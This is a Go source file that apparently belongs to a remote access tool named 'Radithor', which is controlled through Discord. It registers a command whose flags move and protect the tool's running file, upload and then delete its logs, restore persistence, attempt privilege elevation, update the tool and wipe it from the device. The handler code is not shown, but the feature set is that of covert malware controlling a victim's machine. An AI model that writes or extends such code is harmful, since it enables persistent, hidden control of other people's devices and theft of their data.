package commands_this

import (
	"strings"

	"radithor/bot/discord"
)

func (cmd *RadCommand) Exec(ctx *discord.CommandContext, args []string) {
	if len(args) == 0 || !strings.HasPrefix(args[0], "-") {
		ctx.ReplyMsg("You need to provide a flag.")
		return
	}

	cmd.RunFlag(ctx, args[0], args[1:])
}

func (*RadCommand) Name() string {
	return "this"
}

func (*RadCommand) Info() string {
	return "Do things with Radithor related disk files."
}

func CreateCommand() *RadCommand {
	cmd := &RadCommand{}
	cmd.AddFlag("move", "Moves the Radithor file to another location.", move)
	cmd.AddFlag("logs", "Uploads the Radithor log file and deletes it.", logs)
	cmd.AddFlag("persist", "Persists Radithor if it was disabled.", persist)
	cmd.AddFlag("wipe", "Securely removes Radithor from the device.", wipe)
	cmd.AddFlag("update", "Replaces Radithor will a new version.", update)
	cmd.AddFlag("protect", "Protects Radithor's running file.", protect)
	cmd.AddFlag("perms", "List Radithor's running file privileges.", perms)
	cmd.AddFlag("locate", "Locates Radithor's running file.", locate)
	cmd.AddFlag("elevate", "Attempts to elevate Radithor if it isnt already.", elevate)

	return cmd
}

type RadCommand struct {
	discord.FlagCommand
}
